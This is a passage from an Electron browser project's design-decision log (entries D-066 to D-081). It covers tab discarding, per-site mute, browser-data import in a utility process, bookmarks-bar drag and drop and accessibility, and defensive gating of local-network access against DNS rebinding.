windows (private ones too: they lose only in-memory page state, and their entries stay in
memory), among tabs that have a page and have been in the background for at least
**10 minutes** (Chrome's minimum), and are not active, the tab the user just left,
**pinned** (kept like apps, as users expect), audible, loading, crashed or waiting on a
permission, sign-in or external-app prompt. Two exclusions protect what discarding would
lose:

- **Calls:** Electron 45 has no "this page is capturing now" signal, so a tab whose page was
  granted the camera, microphone or screen capture (`media`, `display-capture`; the
  permission handler tells the tab, on prompts and remembered allows alike) is kept until
  its next document.
- **Typed text:** Electron cannot tell whether a page has a `beforeunload` handler or
  unsaved form input. A tab the user typed into since its document loaded is kept: a
  character, Backspace/Delete, IME composition or a Cmd/Ctrl shortcut (paste) seen by the
  tab's `input-event` (keyboard events carry `key` at run time). Mouse-only form changes
  are not seen; the 10-minute background minimum covers them only partly.

A discarded tab becomes M8's `UnloadedTab` with its entries, title, icon, group, pin and the
user's own mute (a site's mute is applied again when the page loads, D-067), and loads
again when activated. Downloads are not a reason to keep a tab: Chromium's downloads
survive the tab closing.

**Rejected:** Chromium's own tab discarding (not exposed by Electron); app metrics (they
show our use, not the system's pressure); discarding several tabs at once; running script
in the page to look for filled-in forms (page script can lie, and main does not run code
in web content); treating every mouse click as interaction (it would keep almost every
tab).

### D-067 — Per-site mute in its own table (2026-12-01)

**Decision:** "Mute Site" in the tab menu mutes every current and future tab of the tab's
origin (http(s) only). Muted origins are a separate `muted_sites` table (origin, when;
at most 2,000, the oldest dropped), not D-032's permission store: muting is not a
permission the site asks for, and the permission store's shape (permission × decision)
does not fit. A tab applies it when a navigation commits; a tab muted by its site is
unmuted when the site is unmuted, while a tab the user muted stays muted (D5's per-tab
mute is unchanged and not persisted). The two are kept apart through discarding and moves:
a tab without a page carries only the user's mute, shows its site's mute while the site is
muted, and gets it again from its page's commit when it loads. Private windows see the profile's list plus their
own changes in memory (`createPrivateMutedSites`), never written. Settings → Privacy lists
muted sites and unmutes them.

**Rejected:** storing it as a site permission (D-032); muting by host or registrable
domain (an origin is what the rest of the browser keys on).

### D-068 — macOS's own window restoration is off (2026-12-01)

**Decision:** At startup, before the app is ready, main registers the macOS user default
`ApplePersistenceIgnoreState = YES` for its own process (`systemPreferences.registerDefaults`,
`src/main/app/window-restoration.ts`). AppKit then ignores its saved window state at launch.
Dainamo's session restore (D-063) remains the only thing that reopens windows.

**Why:** AppKit saves state for every Electron window but cannot recreate one (the log
says `Unable to find className=(null)`). After the app crashes, AppKit shows a modal "quit
unexpectedly while reopening windows" alert at the next launch. The alert runs inside
`finishLaunching`, so Electron is not `ready` and no window opens until someone answers it.
This caused the flaky e2e launches in `windows.spec.ts`: a main-process crash on quit
earlier in the run (in `window-placement.spec.ts`) made a later launch wait on this alert
until it timed out. Real users would get the same startup-blocking question, and their
answer would change nothing.

**Rejected:** writing the default with `setUserDefault`, which would persist in the user's
preferences; passing `-ApplePersistenceIgnoreState YES` only in the e2e launcher, which
would hide the problem in tests and leave it in the product.

### D-069 — Import limits: 100 MB files, 1 GB databases, 100,000 bookmarks, the newest 250,000 visits (2026-12-01)

**Context:** D-056 kept imports small (10 MB, 25,000 items) because they were parsed and
saved on the main process in one go. D8 moves parsing into a utility process (D-071) and
saves in small batches (D-070), so the limits now protect memory and the profile, not the
main thread.

**Decision** (`src/shared/import.ts`; supersedes D-056's limits):

- **Files** (Netscape HTML, Chrome's `Bookmarks` JSON, Safari's `Bookmarks.plist`): at most
  100 MB, regular files only. Measured on an Apple-silicon Mac (Node, outside the app):
  100 MB of HTML parses in about 0.5 s, 120 MB of Chrome JSON in 0.4 s, a 35 MB Safari
  plist in 0.84 s. A Firefox HTML export with icons now fits.
- **Databases** (`places.sqlite`, Chrome's `History`, Safari's `History.db`, with their
  `-wal`): at most 1 GB together, because each is copied before it is read (D-071).
- **Bookmarks:** at most 100,000 bookmarks and folders per import, and never more than the
  profile has room for (100,000 nodes in all, D-053). A larger file is cut and the result
  says so. Every entry a parser looks at counts, skipped ones included (non-dictionaries,
  proxies, unknown kinds, separators, non-web URLs), and the walk stops after 4× the
  limit; Safari's walk also visits each folder dictionary once (a plist may list one
  folder many times through shared objects). A file of millions of skipped entries, or a
  plist whose shared objects describe a huge tree, therefore ends quickly: the review's
  200 KB plist (one folder listed 100,001 times, sharing 20,000 skipped children) took
  29 s before this rule and now ends in milliseconds (unit-tested). Chrome's JSON is a
  plain tree after `JSON.parse` and the HTML tokenizer is linear, so their walks are
  linear in the file size.
  Depth: 18 levels below the import folder, as before.
- **History:** the visits of the last 90 days (Dainamo keeps 90 days, D-022; older ones
  would be expired at once), newest first, at most 250,000. The result says when visits
  were left out because of the cap.
- Titles stay at 1,024 characters (D-058); history URLs at D2's history URL limit.

**Rejected:** no limit (a hostile or corrupt file could still exhaust the parser process's
memory); keeping D-056's limits (they refused real Firefox exports with icons).

### D-070 — Duplicates on import, saving in batches, and what cancelling keeps (2026-12-01)

**Decision:**

- **Bookmark duplicates** (`src/main/import/duplicates.ts`): an imported bookmark whose
  URL (normalised by `bookmarkUrlOf`, fragment kept) is already bookmarked **anywhere** in
  Dainamo is skipped, as Chrome's importer does. Repeats inside one import are kept (the
  other browser had them in several folders on purpose). A folder left empty only because
  of skipped duplicates is dropped; a folder that was empty in the source is kept when the
  import adds at least one bookmark. If no new bookmark remains, no "Imported from …"
  folder is created, so empty folders alone are not imported. Importing the same browser
  twice therefore adds nothing the second time, and the result says "No new bookmarks".
- **History duplicates:** a visit whose URL and time (in ms) match a stored visit is
  skipped (`HistoryRepository.importVisits`), so re-importing adds nothing.
- **Batches:** the import process sends bookmarks in messages of 1,000 nodes and visits in
  messages of 500. Main saves each batch in its own transaction and yields to the event
  loop (`setImmediate`) between batches; each message from the process also arrives in a
  new task, so input and IPC keep running. Bookmarks are first assembled and de-duplicated
  in memory, then inserted with `BookmarkRepository.appendNodes` (parents referred to by
  id or by position in the batch). Measured on an Apple-silicon Mac (in-memory test
  database, the test file run alone): 100,000 visits in 402 slices, median 4 ms, longest
  8.8 ms; 99,000 bookmarks and folders in 199 slices, median 5 ms, longest 13.3 ms. In the
  full parallel unit suite the longest slices reached 60–125 ms (other workers on the CPU,
  garbage collection), so the test asserts a median under 25 ms and no slice over 250 ms.
- **Cancel** stops after the batch being saved: what was saved stays (bookmarks in their
  "Imported from …" folder, visits in history), and the result reports it. There is no
  undo: the folder can be deleted, history entries removed as usual.
- **Stopped early:** if the user deletes or moves the "Imported from …" folder (or one of
  its new subfolders) while batches are saved, or bookmarks fill up meanwhile, the next
  batch is refused. The import does not fail: the bookmarks part reports what was saved
  and `stopped: 'folder-changed' | 'full'`, the page says the import stopped early and
  that the saved bookmarks stay, and history goes on. "Too many" is a failure only when
  it is known before anything is added. An error in Dainamo itself (the start call
  rejects) is shown as "The import stopped because of an error. Anything it saved before
  stays", never as "could not be started".
- **One import at a time.** A second request while one runs answers "busy". Quitting
  cancels the running import and waits for its current batch (`onShutdown('import')`,
  before storage closes).
- **Main checks everything again:** node ids in order, parents that exist, depth, URLs
  equal to their `bookmarkUrlOf` form, no more nodes and no more visits than the job
  allows, no part the job did not ask for, and the order of each part (chunks, then
  exactly one `*-end` or `task-failed`, nothing after it). A violation kills the process
  and fails the parts not finished yet; a finished part keeps its result. A process that dies midway fails the part; visits saved before stay (logged).

**Rejected:** merging into the user's own folders by title (surprising moves, ambiguous
matches); one transaction per import (blocks main for seconds at 100,000 rows); rolling
back on cancel (the user sees progress being saved and can delete the folder).

### D-071 — Import files are read and parsed in an Electron utility process (2026-12-01)

**Context:** imports read untrusted files (D-056) and other browsers' databases. Parsing
on the main process limited file sizes and risked stalls; a crash in a parser would take
the browser down.

**Decision:**

- **One utility process per import** (`utilityProcess.fork`, service name "Dainamo
  Import"), started when the user imports and killed when the import ends, is cancelled,
  or the app quits. `src/main/import/worker/` holds its code: the Netscape, Chrome JSON
  and Safari plist parsers, and `node:sqlite` reads of copied databases.
- **Build:** electron-vite builds `worker/import-worker.ts`, imported by main with
  `?modulePath`, as one self-contained file, `out/main/chunks/import-worker-<hash>.js`,
  inside `app.asar`. `scripts/verify-build.ts` fails if main does not refer to exactly one
  such bundle, if the bundle imports anything but `node:fs`, `node:fs/promises`,
  `node:path` and `node:sqlite` (no Electron, network or child-process modules), or if any
  other chunk appears next to main's bundle. The package check requires the bundle inside
  the archive. The `--dainamo-check-import-process` switch, together with the environment
  variable `DAINAMO_SMOKE_IMPORT_CHECK=1` (the switch alone does nothing, so ordinary
  arguments from a link or shortcut cannot trigger it), makes the app run one tiny
  import of its own at startup (a one-bookmark file in its job folder, nothing saved) and
  log the outcome; the packaged smoke test uses it to prove the bundle loads and answers
  from the packaged app.
- **Protocol** (`src/main/import/protocol.ts`): main sends one job (task kinds, formats,
  the paths main resolved, limits, the private temp folder); the process answers with
  bounded messages (`bookmarks`, `bookmarks-end`, `history`, `history-end`,
  `task-failed`, `done`), each zod-validated by main, and sends the next only after main's
  `next`. An invalid message, an exit or 120 s of silence ends the import (the process is
  killed). The process exits on any message it does not expect.
- **Hardening, honestly scoped:** the process gets a minimal environment (no
  `NODE_OPTIONS`, no `ELECTRON_*`), no stdio, and no network-capable modules in its bundle
  (build-checked). It is **not an OS sandbox**: Electron's Node-enabled utility processes
  run with the user's file access, and Node's permission model (`--permission`) is not
  honoured in Electron 45's utility processes (checked: `process.permission` is undefined
  and reads outside the allowed folders succeed). The separation protects the main process
  from parser crashes, memory blow-ups and stalls; it does not stop a parser bug from
  reading files the user can read. No `disclaim` on macOS: the process reads Safari's data
  under Dainamo's Full Disk Access.
- **Copies, not originals:** databases are copied (with their `-wal`, which holds a
  running browser's newest writes, or Chrome's `-journal`) into
  `<userData>/import/dainamo-import-XXXXXX` (mode 0700), opened read-only and deleted
  when the job ends. The side file is copied **before** the database: a WAL copied first
  holds only frames the later database copy may already contain (replaying them is
  harmless), and a journal copied first can only roll the copy back to an earlier
  consistent state. A copy with a journal is opened writable so SQLite can roll it back,
  then set `query_only`. A copy that still does not open as a database (torn by a write
  in between) is made once more before the file counts as unreadable. Job folders left by a crash are
  removed at the next start. The originals are only ever read.

**Rejected:** a `worker_thread` (shares main's process: a crash or out-of-memory still takes
the browser down); a hidden sandboxed renderer (no `node:sqlite`, and a whole renderer for
parsing); opening the other browser's database in place (locked while it runs, and the
`-wal` data would be missed or the file touched). This reverses D-056's "parsing stays on
the main process".

### D-072 — Firefox and Safari: where their data is and how it is read (2026-12-01)

**Decision** (`src/main/import/browser-sources.ts`, `worker/browser-databases.ts`,
`worker/safari-bookmarks.ts`, `worker/bplist.ts`):

- **Detection only on request:** Settings → Import looks for browsers when it opens (and
  on "Look again"); nothing is read at startup. Pages name a browser and an opaque profile
  id from that list (`Default`, `0:Profile1`, `default`); main resolves it again from a
  fresh listing and never accepts a path.
- **Firefox:** profiles from `profiles.ini` (`[ProfileN]` with `Path` and `IsRelative`;
  the `[Install…]` default listed first) under `~/Library/Application Support/Firefox`
  (macOS), `%APPDATA%\Mozilla\Firefox` (Windows), and on Linux `~/.mozilla/firefox`,
  `$XDG_CONFIG_HOME/mozilla/firefox`, the snap (`~/snap/firefox/common/.mozilla/firefox`)
  and Flatpak (`~/.var/app/org.mozilla.firefox/.mozilla/firefox`) folders. A profile is
  listed when it has `places.sqlite`. Bookmarks come from `moz_bookmarks` joined with
  `moz_places`: the toolbar, menu, "Other Bookmarks" and mobile roots become folders;
  separators and `place:` queries are left out silently; other non-web URLs are counted as
  left out; a damaged tree is walked once per folder. Only the macOS paths were tried,
  with fixture profiles; the Windows and Linux paths are documented, never run.
- **Safari (macOS only):** `~/Library/Safari/Bookmarks.plist` and `History.db`. The plist
  is binary and is read with **our own bplist00 parser** (no new dependency): bounded
  object count, offsets and lengths checked against the file, each object decoded once
  (shared references cannot blow up), cycles and nesting deeper than 64 refused,
  dictionaries with a null prototype. It is unit-tested on hand-built files and fuzzed
  with 25,000 mutated and random inputs, which may only raise its own error. The Favorites
  bar and the Bookmarks menu become folders; **the Reading List is imported as a "Reading
  List" folder** of ordinary bookmarks (Dainamo has no reading list, and dropping it
  silently would lose data). Proxies (History, Bonjour) are skipped.
- **Full Disk Access:** macOS refuses Safari's folder without it (EPERM). Detection shows
  Safari as "Needs Full Disk Access" with the steps (System Settings → Privacy & Security →
  Full Disk Access, turn on Dainamo Browser, reopen Dainamo); an import that hits EPERM
  explains the same, once, and nothing crashes. Dainamo never asks for the permission
  itself. Real Safari data under real macOS privacy protection was **not** tested (the e2e
  test uses a fixture folder Dainamo can read; the EPERM mapping is unit-tested).
- **Chrome** keeps D-057's listing, now also for profiles that have only `History`.

**Rejected:** an npm plist parser (a dependency for a few hundred lines); asking for Full
Disk Access at startup; importing Safari's Reading List preview text or Firefox tags.

### D-073 — History import: times, typed visits, and what counts as a visit (2026-12-01)

**Decision:**

- **Times** are converted exactly: Chrome stores microseconds since 1601 (read as
  `bigint`, since they exceed 2^53), Firefox microseconds since 1970, Safari seconds
  (float) since 2001; Dainamo stores milliseconds since 1970. Visits keep their own time.
- **Kept:** top-level visits to http(s) pages (`historyUrlOf`: no credentials, no fragment,
  D2's URL length limit), with cleaned titles. **Left out:** Chrome's subframe transitions
  and hidden URLs; Firefox's embed, download and framed-link visits and hidden places;
  Safari's failed loads and redirect sources. Non-web URLs are counted as left out.
- **Typed visits** feed D2's `typed_count`: Chrome's `TYPED` transition and Firefox's typed
  visit type. Safari does not record this. Imported pages appear in address-bar
  suggestions like visited ones (same `urls` rows and `match_key`).
- A page's title is its newest visit's title (an older imported visit never replaces a
  newer title). Favicons are not imported (they load on the next visit).
- **Private windows cannot import:** Settings is not served in a private session (D-050),
  and the import channels are allowed for `dainamo://settings` only.

### D-074 — One "Import browser data" flow in Settings (2026-12-01)

**Decision:**

- Settings → Import (`dainamo://settings/import`) lists the browsers found (Chrome,
  Firefox, Safari) plus "Bookmarks HTML file", a profile picker when a browser has several,
  "Bookmarks" and "History from the last 90 days" checkboxes, progress while it runs
  ("Saving… 1,200 bookmarks, 40,000 visits saved"), Cancel, and a summary (imported,
  skipped duplicates, left out, cut short, failures with what to do) with a link to the new
  folder. The bookmarks page's "Import…" opens this section; D5's Chrome dialog and the
  `bookmarks:import-html`, `list-chrome-profiles` and `import-chrome` channels are gone.
  Export stays on the bookmarks page.
- Channels `import:list-browsers`, `import:start`, `import:state`, `import:cancel` and
  the `import:progress` and `import:finished` events are for `dainamo://settings` only.
  A settings page reloaded or opened while an import runs asks `import:state` on load:
  it shows the running import with its progress and Cancel, then hears the result through
  `import:finished` (main sends progress and the result to the page that started the
  import and to every settings page that asked meanwhile). `import:start` takes a
  source, an opaque profile id (none for an HTML file, whose path comes from a native
  dialog main opens) and what to import.
- **Tests point main at fixture profiles through `HOME`:** main computes browser locations
  from `os.homedir()` on each use, and e2e tests set the main process's `HOME` through
  Playwright's `app.evaluate` (as D5's Chrome test did). No page can change main's
  environment, so the product has no test-only code path for it.

**Rejected:** separate per-browser buttons on the bookmarks page (two places for one job);
remembering past imports ("last imported on …").

### D-075 — Drag and drop on the bookmarks bar: one main-side drop intent (2026-12-01)

**Decision:** Every drop onto the bookmarks bar, and every row drag on the bookmarks page,
is one IPC intent, `bookmarks:drop {source, parentId, slot}`, and main does the work. The
source is a bookmark id (a move), a tab id (bookmark that tab's committed page; the tab
stays where it is) or a link (`{url, title}`, bounded by zod and re-validated by the
bookmark service: http(s) only, credentials dropped, title cleaned, D-058). `slot` is the
gap the user dropped into, counted **before** the move, so the UI never does index
arithmetic; main converts it (`indexForSlot`: one less when the node moves later in its own
folder). Main checks the parent is a folder, the move has no cycle and stays within the
depth bounds, then announces the change and every bar redraws.

- From the browser UI, the target must be the bar root or a folder directly on the bar:
  the bar never shows anything deeper, so main refuses anything else (`invalid-request`).
  From `dainamo://bookmarks`, only bookmark sources are accepted (the page has no tabs and
  no links to drop).
- A folder takes a drop **on** its middle half (into it, at its end); the outer quarters
  and other items are split at their middle into a gap, shown by a 2 px accent marker as in
  D7's tab strip. Folders do not open on hover. A folder is never dropped into itself.
- What is being dragged is known only from the renderer's own module state
  (`ui/internal-drag.ts`, used by the bar and by the bookmarks page), set by its own
  `dragstart`. `DataTransfer` data is never trusted for it: a page can put any type in a
  drag. The drag also gets a random per-drag type (`application/x-dainamo-drag-<uuid>`),
  and the remembered drag counts only for events that carry it; any other drag makes it
  forgotten, as do `dragend` and `drop` anywhere in the window. A source that disappears
  mid-drag (the page icon when the tab stops being bookmarkable, a deleted bar item, the
  bar hidden) therefore never leaves a stale drag that a later file or text drop would
  turn into a bookmark or a move. Anything else carrying `text/uri-list` is a link drop.
- A tab dragged out of the strip (D7's pointer drag) and released over the window's bar
  becomes a tab drop only if main confirms that this window is the one under the pointer
  (`tabs:drag-over-own-window`, the topmost window by focus order); over a window in front
  of it, D7's drop runs. The tab drag is cancelled and the tab stays. The address bar's
  page icon is a native drag source with the same tab source; it carries the page's URL
  and an escaped `<a href>title</a>` so other windows and apps get the title too.
- Private windows: drops create bookmarks, as in Chrome and as the star already does.
  Bookmarks are the one thing a private window writes to the profile (D-051).
- Esc cancels (Chromium ends the HTML drag; D7's own drag handles a tab).

**Rejected:** sending a target index computed in the renderer (two sources of truth for
positions); a separate channel per source; opening folders on hover while dragging (slow
to use, and a native menu cannot be a drop target); reading the dragged id from
`DataTransfer` (forgeable by pages).

**Not done:** a bar item dragged onto another window's bar is added there as a copy (a
link bookmark), not moved: the other window's renderer has no record of the drag. Making
it a move needs a main-side registry of active drags keyed by the per-drag type, which can
come later. _(Done in D12: D-084 adds that registry; bar items and bookmarks page rows
move between windows and surfaces. D-086 hides the bar's tab marker under another
window.)_

### D-076 — The bookmarks page's folder tree loads lazily and is virtualized (2026-12-01)

**Decision:** The page no longer reads every folder (`get-folders`) to draw its tree. It
lists the two roots, then a folder's subfolders when that folder is expanded, through
`bookmarks:list-subfolders {parentId?, after?}` (`dainamo://bookmarks` only): 500 at a
time, each with `hasSubfolders` so leaf folders show no chevron, plus the folder's
subfolder count. Paging is keyset by **the last folder loaded**: `after` is its id, main
reads where it is now and returns the folders after that position. If it is gone or in
another folder, main returns the first page with `restarted: true`. The page loads the
branch again from its start (one page further than before) when the answer is restarted,
when the count changed, or when it repeats a folder already shown, so a concurrent delete,
insert or move never makes "Show more" skip or repeat folders. The queries use the partial
index `bookmarks_folders (parent_id, position) WHERE url IS NULL` (a unit test reads the
query plan: no scan, no temporary B-tree). A branch longer than 500 ends in a "Show N more
folders" row. Collapsing a folder forgets its loaded branch. The path to a folder opens
once, when it is chosen (a refresh does not reopen an ancestor the user collapsed), and a
refresh merges into the current state, so a folder toggled while it runs keeps its
toggle. Rows are 30 px and only those in view (plus 10 above and below) are drawn; the
focused row is always drawn so focus survives scrolling.

Measured on macOS arm64 (built app, Playwright, 100,000 nodes: 5,000 folders and 95,000
bookmarks, one folder with 1,199 subfolders): opening the page 89–150 ms, expanding the
1,199-subfolder folder 51–66 ms (542 rows, under 120 drawn), "Show 500 more" 95–98 ms,
selecting a folder with 99 subfolders and 19 bookmarks 108–124 ms (six runs).

**Rejected:** loading the whole tree and virtualizing only the drawing (the IPC and the
React state still grow with the profile); paging by offset or by the last position
(positions are dense and renumber on every insert, move or delete, so a position is an
offset in disguise: folders are skipped or repeated after a concurrent change); a
virtualization library (a fixed row height makes it a few
lines, and AGENTS.md asks for no new dependency).

The "Move to…" dialog still reads every folder when it opens (it is a flat list).

### D-077 — The bookmarks bar is a toolbar; the bookmarks page tree is an ARIA tree (2026-12-01)

**Decision:** The bar is `role="toolbar"` with one tab stop (roving `tabindex`) over its
items and the "»" button: Left/Right move without wrapping, Home/End go to the ends,
Enter/Space open (the button's own behaviour), Down or Enter on a folder or "»" opens its
native menu, and Shift+F10 or the context-menu key opens the item's context menu anchored
below the item. The tab stop is kept by item id, so it follows its item when others are
added or removed around it; when the focused item is deleted, the item now in its place
(or the last) takes the focus. The "Focus Bookmarks Bar" command focuses the bar's tab
stop: Cmd+Option+Shift+B on macOS, Alt+Shift+B elsewhere (the Windows and Linux key matches
Chrome's). It is in the Bookmarks menu. Main first checks that the bar is shown and has an
item; otherwise it does nothing, so the focus stays in the page instead of moving to the
browser UI. On macOS the
Option-modified key reports `ı`, so the binding matches on the physical key code, as other
Option shortcuts do. The page's folder tree follows the WAI-ARIA tree pattern
(`aria-level`, `aria-setsize`, `aria-posinset`, `aria-expanded`, `aria-selected`;
Up/Down/Home/End, Right expands or enters, Left collapses or goes to the parent,
Enter/Space selects, typing a character jumps to the next folder starting with it). Focus
rings are the theme's `:focus-visible` outline (`--focus-ring`), drawn inside bar items so
neighbours do not cover it.

**Rejected:** Cmd/Ctrl+Shift+B variants (taken by "Toggle bookmarks bar", D-054);
Alt+Shift+T (Chrome's "focus the toolbar", which Dainamo does not have yet); wrapping
arrow keys (WAI-ARIA leaves it optional; not wrapping matches the tab strip).

### D-078 — Local network access by resolved and connected address (2026-12-01)

**Context:** D-060 classified targets by host name and address literal only, so a public
name resolving to a loopback, private or link-local address (a public DNS record for a LAN
host, `/etc/hosts`, DNS rebinding) passed as public. D-060 rejected `resolveHost` and
`onResponseStarted.ip`; D10 measured both again in Electron 45.5 (probe apps, D-080).

**Decision:** two checks, both feeding the unchanged D-060 policy (same permission, prompt
and requester rules), for targets whose host is a **name that is public by name**
(`checksAddresses`; literals and local names are already exact):

- **Before the request (resolved address):** when the requester would be gated for a local
  target (a public page without a stored allow; not for allowed sites, local pages,
  browser-initiated loads or other-site top-level GETs), `onBeforeRequest` holds the
  request until `session.resolveHost` answers. If any address is non-public, the request is
  judged as a local target before anything is sent. **Every gated request is looked up:**
  Dainamo keeps no answer cache of its own, so an answer lives only as long as Chromium's
  host cache keeps it (the DNS TTL). A lookup that takes over 10 s counts as local; a name
  that does not resolve counts as local for WebSockets (they get no connected-address
  check) and as public for http(s) (the load fails the same way, or the connected address
  shows where it went). `local-network-resolver.ts`.
- **On the response (connected address):** `webRequest.onHeadersReceived` carries the
  connected `ip` at runtime (not in Electron's typings; observed) and can cancel before the
  page sees the response. A public-named response from a non-public address is judged as a
  local target; a prompt holds the response until the user answers. Chromium reports the
  address it actually used, which a rebinding DNS cannot fake. Redirect responses pass
  through it too. Only the proxy route is consulted here, never the site's name.
- **Proxies:** `session.resolveProxy` gives the route (cached per origin for 10 s, at most
  512, dropped when the machine wakes, `powerMonitor` `resume`). The name is looked up
  beforehand only when a direct connection is the first choice: otherwise the proxy
  resolves it, and a lookup here would leak the name past it. The connected-address check
  stays on whenever a direct connection is possible (`PROXY p; DIRECT`): a response whose
  `ip` is one of the proxies' addresses (literals, or their names resolved) came through
  the proxy and is not judged; any other address is. Only `never`-direct routes skip it. An
  unknown route (`resolveProxy` failed or took over 10 s) counts as direct.
- **Lookups and the wire:** a page load after `resolveHost` reused the answer (observed:
  0.9–2.5 ms of DNS instead of 33 ms). But `onBeforeRequest` also runs for requests that
  never need a lookup (HTTP-cache hits, reused or coalesced connections), and Chromium's
  host cache may be partitioned by site, so the pre-check can send DNS queries the load
  would not have sent. They go to the same resolver (the session's, with its secure DNS
  settings); private windows resolve in their own session.

**Scope and cost (macOS arm64):** the pre-check applies to essentially every request a
public page makes to another host name (third-party scripts, images, fonts, beacons),
because no such site has the permission. Each costs a `resolveHost` round trip (0.042 ms
when Chromium has the answer, probe app; otherwise the DNS time, which the load then mostly
saves) plus about 15 µs of gate code (100,000 requests, unit benchmark). `resolveProxy`
took ~21 ms the first time in a session (the system proxy configuration, which the first
load needs anyway), then 0.03–0.3 ms, once per origin per 10 s. Every response also makes
the `onHeadersReceived` round trip to the main thread: a loopback fetch went from 0.321 to
0.333 ms (300 requests), and the gate spends 0.3–0.7 µs on a response from a public address.

**Not covered:**

- **The TTL-0 race:** `resolveHost` and the connection's own lookup are two queries when
  the name is not cached (a rebinding DNS answers with TTL 0). The attacker can answer
  public to the first and local to the second. For http(s) the connected-address check
  then withholds the response, but the request **was sent** (a blind write to a router
  lands). For WebSockets nothing catches it: handshake responses carry no `ip` (observed).
- Routes whose first choice is a proxy are judged by name before sending.

### D-079 — Requesters by where their documents came from; top-level navigations by address (2026-12-01)

**Context:** with D-078, an intranet site under a public-looking name (`wiki.corp.example`
→ 10.x) would count as a public page reaching a local target for its own subresources:
prompts, and plain-http intranet sites refused outright (they cannot be asked, D-032).
Chromium's LNA judges the requester by its document's connected address.

**Decision:**

- **Records:** the gate keeps, per tab, the address space each origin's documents (main and
  subframe responses it let through, not via a proxy) came from, and the same per session
  for requests no tab makes (service workers). A requester whose name is public counts as
  local when its origin is recorded local in the tab (or, without a tab, in the session).
  `local-network-spaces.ts`; at most 256 origins per tab and 1,024 per session (when full,
  local records are not added and public ones are never dropped).
- **Public is sticky:** once any document of an origin came from a public address, the
  origin stays public in that tab and in the session. Otherwise a rebinding site could make
  a later local document of its origin (a top-level GET from another site, or one that never
  commits, like a download) turn its earlier documents or its service worker local.
- **Local is fragile** (an origin turns public, for good, in the tab and the session):
  - when any response of the origin (except a WebSocket handshake, which delivers no code)
    arrives from a public address, through a proxy, or without an address (a service
    worker's answer): code from elsewhere may now run in its documents;
  - when a document of the origin commits (`did-frame-navigate`, HTTP status > 0) without
    its own response having come from a local address in that tab (a service worker served
    it). Each local document response is held as verified (at most 32 URLs per tab) until
    the commit of that URL uses it. Error pages and other non-HTTP commits are ignored.
- **Top-level navigations:** D-061 still allows a public page's top-level GET into the local
  network, including to a public name on a local address (a link from webmail to an
  intranet host keeps working). The exception: a public page navigating **to its own
  origin** whose address turned out local is DNS rebinding, so it is refused like a form
  post unless the site is allowed.

**Not covered:**

- A commit is reported to main over a different path than the new document's first
  requests. If a request from a service-worker-served document arrived before its commit,
  it would still see the origin as local. Not observed: the e2e test's document was public
  for its first request.
- A local response that becomes a download stays verified until the next commit of that
  URL in the tab.
- Rebinding through a cross-origin hop (site A has site B send a window A can script to
  A's rebound name) lands a same-origin local document that a window of A can read.
  Chromium's LNA does not gate top-level navigations either.
- Intranet sites whose documents or scripts a service worker serves lose their local status
  (prompts, or refusals for plain http). Requests from documents with no record count by
  name.

### D-080 — Chromium's LNA stays off in Electron 45; how D10 is tested (2026-12-01)

**Observed (probe app, Electron 45.5 / Chromium 140):** with
`--ip-address-space-overrides=<page>=public`, the DevTools protocol reported the page as
`initiatorIPAddressSpace: Public`, but `localNetworkAccessRequestPolicy: Allow` for every
request. That held with `LocalNetworkAccessChecks` (with and without
`LocalNetworkAccessChecksWarn/false`), `LocalNetworkAccessForWorkers`,
`PrivateNetworkAccessSendPreflights` and `PrivateNetworkAccessRespectPreflightResults`
enabled. Fetches and a POST to 127.0.0.1 and to a name mapped to it succeeded, no preflight
reached the server, and neither Electron's permission request nor check handler was called
(though their typings list `local-network-access`, `local-network` and `loopback-network`).
So D-060's conclusion stands; Dainamo's gate is the enforcement, and no feature flag is set.

**Tests:** e2e maps test names with Chromium's `--host-resolver-rules` (which
`session.resolveHost` honours too, observed) and passes `--no-proxy-server` (a proxy on the
test machine would change the outcome by design).

- **Rebinding:** a rebinding DNS cannot be reproduced with fixed rules, so
  `DAINAMO_E2E_REBINDING_HOSTS` (unpackaged builds only, at most 8 names, like
  `DAINAMO_E2E_PUBLIC_ORIGINS`) makes the pre-connection lookup report a public address for
  listed names that still connect to 127.0.0.1. That is the state the TTL-0 race leaves
  behind.
- **Service worker:** the test registers one under `--unsafely-treat-insecure-origin-as-secure`
  for the plain-http intranet fixture.
- **WebSocket rebinding:** a name changing its answer between two connections is
  unit-tested only (a fake resolver).
- A real DNS server changing answers mid-test was not used.

### D-081 — Discarding asks the page's `beforeunload` first; "Leave site?" for the user's own actions (2026-12-01)

**Decision (discarding):** A tab picked for discarding (D-066) is unloaded with
`webContents.close({ waitForBeforeUnload: true })`, which runs the page's `beforeunload`
handlers first. If one objects, Electron emits `will-prevent-unload`, and main applies
Chrome's gesture rule (`unloadVerdict` in `src/main/tabs/unload-policy.ts`): the objection
counts only if the user acted on the current document or the page had sticky activation
when it was checked. "Acted" follows Chromium's activation rule on `input-event`
(`activatesPage`): a mouse button pressed, a key pressed other than a modifier or lock key
alone (the Cmd of Cmd+W reaches the page before the shortcut is consumed) or Escape, a
touch ended or a tap. The activation is
read as `navigator.userActivation.hasBeenActive` in the same isolated world as D-082 (no
answer counts as active). Otherwise main calls `preventDefault()` and the page goes. A
counted objection is not overruled: the unload is cancelled (no dialog), the page stays
exactly as it was and the tab is **held**: not discarded again until its page commits a new
document (same-document navigations such as `pushState` keep the hold) or the user
activates the tab, after which the next discard attempt asks again. If the page goes, its
webContents is destroyed and the TabManager's `destroyed` listener turns the tab into the
`UnloadedTab` built from what the tab read before the unload started (entries, title,
icon, the user's mute), instead of closing it; that also holds if the tab moved to
another window meanwhile, and a tab the user activated meanwhile loads again at once
(the unload cannot be called back). The discarder waits at most 5 s for an answer; after
that the attempt is `pending` (the tab is skipped while it is), the check moves on, and a
late answer is still applied. A pending attempt ends (`skipped`) when the tab closes, its
renderer crashes or it commits a new document, so a later destruction is never taken for
a discard. When the user activates the tab or starts a browser action on it (Reload,
Back, a typed address) while a discard still waits on its page, the discard is abandoned:
the discarder moves on, and the page's objection goes to "Leave site?" instead of
silently holding the tab (if the page goes anyway, the tab still becomes an unloaded tab,
and loads again if shown). Each check tries at most 3 tabs and discards at most 1; checks
never overlap.

**Decision (the user's own actions):** A typed address, Reload, Back/Forward and closing
a tab, a window or the app no longer end silently at a page whose `beforeunload` objects,
and show no synchronous dialog. `will-prevent-unload` outside a discard: if the user
never acted on the document (input as above) or already chose Leave, `preventDefault()`
and the action proceeds. Otherwise the action is cancelled and main shows an asynchronous,
window-modal `dialog.showMessageBox` with fixed text only ("Leave site?", "Changes you made
may not be saved.", buttons Leave/Stay, Stay the default and the cancel answer; nothing
